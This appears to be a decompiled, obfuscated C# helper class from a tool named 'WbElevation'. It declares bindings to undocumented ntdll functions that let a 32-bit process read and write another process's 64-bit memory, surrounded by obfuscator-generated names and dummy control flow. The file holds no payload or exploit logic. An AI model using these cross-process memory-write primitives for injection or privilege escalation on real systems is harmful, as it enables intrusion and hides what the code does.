using System;
using System.Runtime.InteropServices;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace WbElevation.Helpers;

public class SpecialNativeMetAut
{
	private static SpecialNativeMetAut LQ3mxUUeq76s2sQGUyZ;

	[DllImport("ntdll.dll", EntryPoint = "NtWow64QueryInformationProcess64", SetLastError = true)]
	public static extern int NtQueryPBI64From32(IntPtr ProcessHandle, InternalStructs.PROCESSINFOCLASS ProcessInformationClass, ref InternalStructs64.PROCESS_BASIC_INFORMATION64 ProcessInformation, uint BufferSize, ref uint NumberOfBytesRead);

	[DllImport("ntdll.dll", EntryPoint = "NtWow64ReadVirtualMemory64", SetLastError = true)]
	public static extern int ReadProcessMemory64From32(IntPtr ProcessHandle, ulong BaseAddress, IntPtr Buffer, ulong BufferSize, ref ulong NumberOfBytesWritten);

	[DllImport("ntdll.dll", EntryPoint = "NtWow64WriteVirtualMemory64", SetLastError = true)]
	public static extern int WriteProcessMemory64From32(IntPtr ProcessHandle, ulong BaseAddress, IntPtr Buffer, ulong BufferSize, ref ulong NumberOfBytesWritten);

	public SpecialNativeMetAut()
	{
		VuoAsuUDmIIBkx9B7Gq();
		K4oJbRUddrayKGgpWV9();
		base._002Ector();
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_dbe92a4d709649ae94af33da55439deb != 0)
		{
			num = 0;
		}
		switch (num)
		{
		case 0:
			break;
		}
	}

	internal static void VuoAsuUDmIIBkx9B7Gq()
	{
		jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
	}

	internal static void K4oJbRUddrayKGgpWV9()
	{
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
	}

	internal static bool G1cpu6UwJgyWlelW6BH()
	{
		return LQ3mxUUeq76s2sQGUyZ == null;
	}

	internal static SpecialNativeMetAut tuHEs4UWtPIXU7Zq4eY()
	{
		return LQ3mxUUeq76s2sQGUyZ;
	}
}
